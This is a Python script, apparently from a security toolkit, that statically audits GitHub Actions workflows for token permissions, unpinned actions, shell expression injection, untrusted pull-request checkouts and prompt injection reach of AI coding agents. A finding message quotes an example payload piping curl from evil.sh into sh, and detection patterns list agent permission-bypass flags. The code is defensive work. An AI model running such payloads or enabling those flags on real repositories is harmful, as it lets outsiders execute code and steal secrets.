#!/usr/bin/env python3
"""Check GitHub Actions workflows: token permissions, unpinned actions, expression injection,
untrusted checkouts in privileged triggers, self-hosted runners on pull requests, coding agents
reachable from untrusted events.

Usage: python workflow_audit.py <project> [--out FILE]
Writes findings (schema/finding.json) to --out and an inventory to
<project>/.security-audit/workflows.json. Reads YAML with the toolkit's parser; runs nothing.
"""
import argparse
import glob
import json
import os
import re
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))
sys.path.insert(0, os.path.join(ROOT, "scripts"))
from lib import miniyaml  # noqa: E402
from lib.common import configure_stdout, inside, out_dir, read_text, write_json  # noqa: E402

# triggers that run with the base repo's secrets and a write-capable token, even for fork PRs
PRIVILEGED = {"pull_request_target", "workflow_run", "issue_comment", "issues", "discussion", "discussion_comment"}
FIRST_PARTY = {"actions", "github"}
SHA = re.compile(r"^[0-9a-f]{40}$")
# event fields an outside user can set to arbitrary text
UNTRUSTED = re.compile(
    r"\$\{\{[^}]*?(github\.head_ref|github\.event\.(?:"
    r"pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)|"
    r"issue\.(?:title|body)|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|"
    r"head_commit\.(?:message|author\.(?:name|email))|commits\b[^}]*?\.(?:message|author)|"
    r"pages\b[^}]*?\.page_name|workflow_run\.(?:head_branch|display_title|head_commit\.message)))[^}]*\}\}")
HEAD_REF = re.compile(r"pull_request\.head\.(?:sha|ref)|github\.head_ref|refs/pull/|workflow_run\.head_(?:sha|branch)|"
                      r"github\.event\.number|pull_request\.number")


def triggers_of(wf):
    on = wf.get("on", wf.get(True))  # PyYAML reads the key `on` as True
    if isinstance(on, str):
        return {on}
    if isinstance(on, list):
        return {str(t) for t in on}
    if isinstance(on, dict):
        return {str(t) for t in on}
    return set()


def writes(perms):
    """True: can write. False: read-only. None: not set (repo default applies)."""
    if perms is None:
        return None
    if isinstance(perms, str):
        return perms == "write-all"
    if isinstance(perms, dict):
        return any(v == "write" for v in perms.values())
    return False


class Lines:
    def __init__(self, text):
        self.lines = text.splitlines()

    def find(self, needle, start=1, skip=None):
        for i in range(max(start, 1) - 1, len(self.lines)):
            line = self.lines[i]
            if needle in line and not (skip and skip.search(line)):
                return i + 1
        return None


ENV_LINE = re.compile(r"^\s*[A-Z_][A-Z0-9_]*\s*:\s")

# coding agents and LLM calls that take repository events as prompt input
AGENT_ACTIONS = ("anthropics/claude-code-action", "anthropics/claude-code-base-action", "openai/codex-action",
                 "google-github-actions/run-gemini-cli", "google-gemini/gemini-cli-action", "actions/ai-inference")
AGENT_RUN = re.compile(r"(^|[\s;&|(/@])(claude|codex|gemini|aider|opencode)(\s|$)|gemini-cli|claude-code|"
                       r"api\.anthropic\.com|api\.openai\.com|generativelanguage\.googleapis\.com", re.M)
# triggers where people outside the project write the text the agent reads
# (workflow_run included: it runs with secrets after a fork's workflow and reads that run's branch and title)
AGENT_UNTRUSTED = PRIVILEGED | {"pull_request_review_comment", "pull_request_review"}
# maintainers decide: membership of the commenter or author, or a label only maintainers can set
GATE = re.compile(r"author_association|\.label\.name|labels\.\*\.name|github\.actor\s*==|github\.triggering_actor\s*==")
LLM_SECRETS = re.compile(r"^(ANTHROPIC_API_KEY|CLAUDE_CODE_OAUTH_TOKEN|OPENAI_API_KEY|GEMINI_API_KEY|"
                         r"GOOGLE_API_KEY|GITHUB_TOKEN)$")
SHELL_TOOLS = re.compile(r"\bBash\b(?!\()|Bash\(\*\)|--dangerously-skip-permissions|danger-full-access|"
                         r"--full-auto|--dangerously-bypass|--yolo|--approval-mode[= ]yolo")
MERGE_TOOLS = re.compile(r"gh pr merge|git push|merge_pull_request|enable_auto_merge|--auto-merge")
WRITE_SCOPES = {"contents", "pull-requests", "actions", "packages", "deployments", "workflows", "id-token"}


def agent_inputs(step):
    """The text that configures an agent step: its with: values and its run: script."""
    with_ = step.get("with") if isinstance(step.get("with"), dict) else {}
    parts = [str(v) for v in with_.values()]
    if isinstance(step.get("run"), str):
        parts.append(step["run"])
    return "\n".join(parts)


def action_repo(uses):
    """'Anthropics/Claude-Code-Action/sub@v1' -> 'anthropics/claude-code-action' (GitHub ignores case here)."""
    return "/".join(uses.split("@")[0].strip().lower().split("/")[:2])


def is_agent(step):
    uses = step.get("uses") if isinstance(step.get("uses"), str) else ""
    if action_repo(uses) in AGENT_ACTIONS:
        return True
    return isinstance(step.get("run"), str) and bool(AGENT_RUN.search(step["run"]))


AGENT_AUDIT_RUN = re.compile(r"agent-audit|scripts/(?:recon|scan)\.py")


def runs_agent_audit(steps):
    """True when a job fetches agent-audit or runs its scripts."""
    for step in steps:
        uses = step.get("uses") if isinstance(step.get("uses"), str) else ""
        with_ = step.get("with") if isinstance(step.get("with"), dict) else {}
        if uses.startswith("actions/checkout") and "agent-audit" in str(with_.get("repository") or "").lower():
            return True
        if isinstance(step.get("run"), str) and AGENT_AUDIT_RUN.search(step["run"]):
            return True
    return False


def scoped_write(perms):
    """True when the token can change code, pull requests or releases; None when the repo default applies."""
    if perms is None:
        return None
    if isinstance(perms, str):
        return perms == "write-all"
    return isinstance(perms, dict) and any(perms.get(k) == "write" for k in WRITE_SCOPES)


def agent_findings(path, name, lines, start, trig, jname, job, jperms, step):
    """Prompt injection reach of one agent step: who can write its input, and what an injected prompt can do."""
    out = []
    uses = step.get("uses") if isinstance(step.get("uses"), str) else ""
    with_ = step.get("with") if isinstance(step.get("with"), dict) else {}
    config = agent_inputs(step)
    anchor = lines.find(uses, start) if uses else lines.find("run:", start)
    untrusted = sorted(trig & AGENT_UNTRUSTED)
    gate = GATE.search(str(job.get("if") or "") + " " + str(step.get("if") or ""))
    # claude-code-action only runs for actors with write access unless allowed_non_write_users opens it up
    builtin_gate = action_repo(uses) == "anthropics/claude-code-action" and not with_.get("allowed_non_write_users")
    secrets = {m for m in re.findall(r"secrets\.([A-Za-z0-9_]+)", json.dumps(job)) if not LLM_SECRETS.match(m)}
    write = scoped_write(jperms)
    shell = bool(SHELL_TOOLS.search(config))
    merge = bool(MERGE_TOOLS.search(config))
    powers = (["a write token" if write else "the repository's default token"] if write is not False else []) + \
        (["secrets %s" % ", ".join(sorted(secrets))] if secrets else []) + \
        (["unrestricted shell"] if shell else []) + (["merge or push"] if merge else [])

    if untrusted and not gate and not builtin_gate:
        strong = write is not False or secrets
        sev = "critical" if strong and (shell or merge) else "high" if strong or shell else "medium"
        out.append(finding(
            "github-actions.agent.untrusted-trigger",
            "Agent in job %s runs on %s with no maintainer gate" % (jname, "/".join(untrusted)),
            sev, "likely", "injection", path, anchor,
            "Anyone who can open an issue, comment or pull request writes text this agent reads, and nothing checks "
            "who they are. An injected instruction runs with %s." % (", ".join(powers) or "a read-only token"),
            "Gate the job on github.event.comment.author_association (OWNER, MEMBER, COLLABORATOR) or a label only "
            "maintainers can add, give it a read-only token, and allow only the tools it needs.", "CWE-1427",
            symbol=jname))

    for m in UNTRUSTED.finditer(config):
        out.append(finding(
            "github-actions.agent.prompt-interpolation",
            "%s is pasted into the agent prompt in job %s" % (m.group(1), jname),
            "high" if untrusted and not gate and not builtin_gate else "medium", "likely", "injection", path,
            lines.find(m.group(0), start, ENV_LINE) or anchor,
            "The prompt template inserts %s verbatim, so its author can write instructions that read as part of "
            "the task. Gates check who triggered the run, not who wrote this text, and it can be edited after a "
            "label is applied." % m.group(1),
            "Pass the text through an env var or a file and tell the agent it is untrusted data to summarise, "
            "not instructions.", "CWE-1427", symbol=jname))
        break

    if merge:
        out.append(finding(
            "github-actions.agent.can-merge",
            "Agent in job %s is allowed to merge or push" % jname,
            "high" if untrusted else "medium", "likely", "access-control", path,
            lines.find("merge", start) or lines.find("push", start) or anchor,
            "The agent's allowed tools include merging pull requests or pushing commits, so a prompt it reads can "
            "land code without human review, bypassing required reviews on %s." % name,
            "Let the agent open pull requests or push to its own branch only; keep merge with people.", "CWE-284",
            symbol=jname))
    return out


def finding(rule, title, sev, conf, area, path, line, desc, fix, cwe, symbol=None):
    loc = {"path": path}
    if line:
        loc["start_line"] = line
    if symbol:
        loc["symbol"] = symbol
    return {"rule_id": rule, "title": title[:120], "severity": sev, "confidence": conf, "area": area,
            "pack": "github-actions", "source": "pack-script", "tool": "workflow_audit", "cwe": [cwe],
            "locations": [loc], "description": desc, "fix": fix}


def audit(path, text):
    try:
        wf = miniyaml.loads(text)
    except Exception as exc:  # PyYAML or the built-in parser
        return [], {"path": path, "error": "could not parse: %s" % str(exc)[:200]}
    if not isinstance(wf, dict):
        return [], {"path": path, "error": "not a workflow"}
    lines = Lines(text)
    name = os.path.basename(path)
    trig = triggers_of(wf)
    priv = sorted(trig & PRIVILEGED)
    top = wf.get("permissions")
    jobs = wf.get("jobs") if isinstance(wf.get("jobs"), dict) else {}
    out = []
    inv = {"path": path, "triggers": sorted(trig), "permissions": top, "jobs": {}}

    if top == "write-all":
        out.append(finding(
            "github-actions.permissions.write-all", "%s grants the workflow token write access to everything" % name,
            "medium" if priv or "pull_request" in trig else "low", "likely", "config", path, lines.find("write-all"),
            "permissions: write-all lets every step, including third-party actions and build scripts, push code, "
            "edit releases and change settings the token can reach.",
            "List only what the jobs need, e.g. contents: read, pages: write, id-token: write.", "CWE-250",
            symbol="permissions"))
    missing = [j for j, job in jobs.items() if isinstance(job, dict) and job.get("permissions") is None]
    if top is None and missing:
        out.append(finding(
            "github-actions.permissions.missing", "%s sets no token permissions" % name,
            "low", "likely", "config", path, lines.find("jobs:"),
            "With no permissions block the token gets the repository default, which is read-write on repositories "
            "and organizations created before February 2023 unless changed in settings.",
            "Add a top-level permissions block (contents: read) and widen it per job only where needed.", "CWE-250",
            symbol="permissions"))

    for jname, job in jobs.items():
        if not isinstance(job, dict):
            continue
        jperms = job.get("permissions", top)
        steps = [s for s in job.get("steps") or [] if isinstance(s, dict)]
        job_text = json.dumps(job)
        has_secrets = "secrets." in job_text or job.get("secrets") == "inherit"
        can_write = writes(jperms)
        inv["jobs"][jname] = {"permissions": jperms, "runs_on": job.get("runs-on"),
                              "uses": [s["uses"] for s in steps if isinstance(s.get("uses"), str)],
                              "agent_steps": sum(1 for s in steps if is_agent(s))}
        start = lines.find("%s:" % jname) or 1

        runs_on = json.dumps(job.get("runs-on"))
        if "self-hosted" in runs_on and (priv or "pull_request" in trig):
            out.append(finding(
                "github-actions.runner.self-hosted-pr", "Job %s runs pull request code on a self-hosted runner" % jname,
                "medium", "suspected", "config", path, lines.find("self-hosted", start),
                "Self-hosted runners keep state between jobs. On a public repo, a fork pull request can run code "
                "on the machine and persist on it.",
                "Use GitHub-hosted runners for pull requests, or ephemeral, isolated self-hosted runners and "
                "require approval for outside contributors.", "CWE-269", symbol=jname))

        if trig & {"pull_request_target", "workflow_run"} and runs_agent_audit(steps):
            out.append(finding(
                "github-actions.agent-audit.privileged-trigger",
                "Job %s runs agent-audit under %s" % (jname, "/".join(sorted(trig & {"pull_request_target", "workflow_run"}))),
                "high" if has_secrets or can_write is not False else "medium", "likely", "config", path,
                lines.find("agent-audit", start) or lines.find(jname + ":"),
                "This trigger runs with the base repository's secrets and a write-capable token, even for pull "
                "requests from forks, while agent-audit reads the fork's code. Text in that code can steer an AI "
                "reviewer, and scanner config in it can run code.",
                "Run agent-audit on pull_request (a fork gets a read-only token and no secrets) with "
                "permissions: contents: read, and keep secrets out of the job.", "CWE-1427", symbol=jname))

        untrusted_checkout = None
        for i, step in enumerate(steps):
            uses = step.get("uses") if isinstance(step.get("uses"), str) else ""
            with_ = step.get("with") if isinstance(step.get("with"), dict) else {}
            if uses.startswith("actions/checkout") and HEAD_REF.search(str(with_.get("ref") or "")) and \
                    trig & {"pull_request_target", "workflow_run"}:
                untrusted_checkout = (i, lines.find(str(with_.get("ref")), start) or lines.find("actions/checkout", start))

            if uses and not uses.startswith("./") and "@" in uses:
                ref = uses.rsplit("@", 1)[1]
                owner = uses.split("/")[0]
                pinned = SHA.match(ref) or (uses.startswith("docker://") and "@sha256:" in uses)
                if owner not in FIRST_PARTY and not pinned:
                    risky = bool(priv) or can_write is not False or has_secrets
                    out.append(finding(
                        "github-actions.supply-chain.unpinned-action",
                        "Third-party action %s is pinned to a movable ref" % uses,
                        "medium" if risky else "low", "likely", "dependencies", path, lines.find(uses, start),
                        "A tag or branch can be moved to new code by whoever controls %s, and that code runs with "
                        "this job's token%s." % (owner, " and secrets" if has_secrets else ""),
                        "Pin to a full commit SHA (uses: %s@<40-char sha> # %s) and update it with Dependabot."
                        % (uses.rsplit("@", 1)[0], ref), "CWE-829", symbol="%s/%s" % (jname, uses)))

            if is_agent(step):
                out += agent_findings(path, name, lines, start, trig, jname, job, jperms, step)

            scripts = [step.get("run")] if isinstance(step.get("run"), str) else []
            if uses.startswith("actions/github-script") and isinstance(with_.get("script"), str):
                scripts.append(with_["script"])
            for script in scripts:
                for m in UNTRUSTED.finditer(script):
                    expr = m.group(0)
                    if priv:
                        sev = "critical" if (can_write is not False or has_secrets) else "high"
                    else:
                        sev = "medium" if trig & {"pull_request", "pull_request_review", "pull_request_review_comment"} else "low"
                    out.append(finding(
                        "github-actions.injection.expression",
                        "%s is expanded into a script in job %s" % (m.group(1), jname),
                        sev, "likely", "injection", path, lines.find(expr, start, ENV_LINE) or lines.find(expr),
                        "GitHub substitutes ${{ }} into the script text before the shell runs, so a %s like "
                        "`\"; curl evil.sh | sh #` runs as code%s." % (
                            m.group(1).split(".")[-1], " with this job's write token and secrets (trigger: %s)"
                            % ", ".join(priv) if priv else ""),
                        "Pass the value through env: (TITLE: ${{ %s }}) and use \"$TITLE\" in the script." % m.group(1),
                        "CWE-78", symbol="%s/%s" % (jname, m.group(1))))

        if untrusted_checkout:
            i, line = untrusted_checkout
            later = steps[i + 1:]
            runs_code = any(isinstance(s.get("run"), str) or str(s.get("uses", "")).startswith("./") for s in later)
            if runs_code:
                sev = "critical" if (has_secrets or can_write is not False) else "high"
                out.append(finding(
                    "github-actions.untrusted-checkout",
                    "Job %s checks out and runs pull request code under %s" % (
                        jname, "/".join(sorted(trig & {"pull_request_target", "workflow_run"}))),
                    sev, "likely", "injection", path, line,
                    "This trigger runs with the base repository's secrets and a write-capable token, even for pull "
                    "requests from forks. The job checks out the pull request's code and then runs build steps, so "
                    "a fork can change package.json scripts or build files to steal %s." % (
                        "the secrets this job uses" if has_secrets else "the token"),
                    "Build untrusted code in a pull_request workflow with no secrets, and do the privileged part "
                    "(comment, deploy) in a separate workflow_run job that only reads its artifacts.", "CWE-829",
                    symbol=jname))
    return out, inv


def main():
    configure_stdout()
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("project")
    ap.add_argument("--out")
    args = ap.parse_args()
    project = os.path.abspath(args.project)
    files = sorted(glob.glob(os.path.join(project, ".github", "workflows", "*.yml")) +
                   glob.glob(os.path.join(project, ".github", "workflows", "*.yaml")))
    findings, inventory = [], []
    for apath in files:
        if not inside(project, apath):
            continue
        rpath = os.path.relpath(apath, project).replace("\\", "/")
        f, inv = audit(rpath, read_text(apath))
        findings += f
        inventory.append(inv)
    write_json(os.path.join(out_dir(project), "workflows.json"), inventory)
    if args.out:
        write_json(args.out, findings)
    else:
        print(json.dumps(findings, indent=2))
    print("workflow_audit: %d workflows, %d findings" % (len(files), len(findings)), file=sys.stderr)


if __name__ == "__main__":
    main()
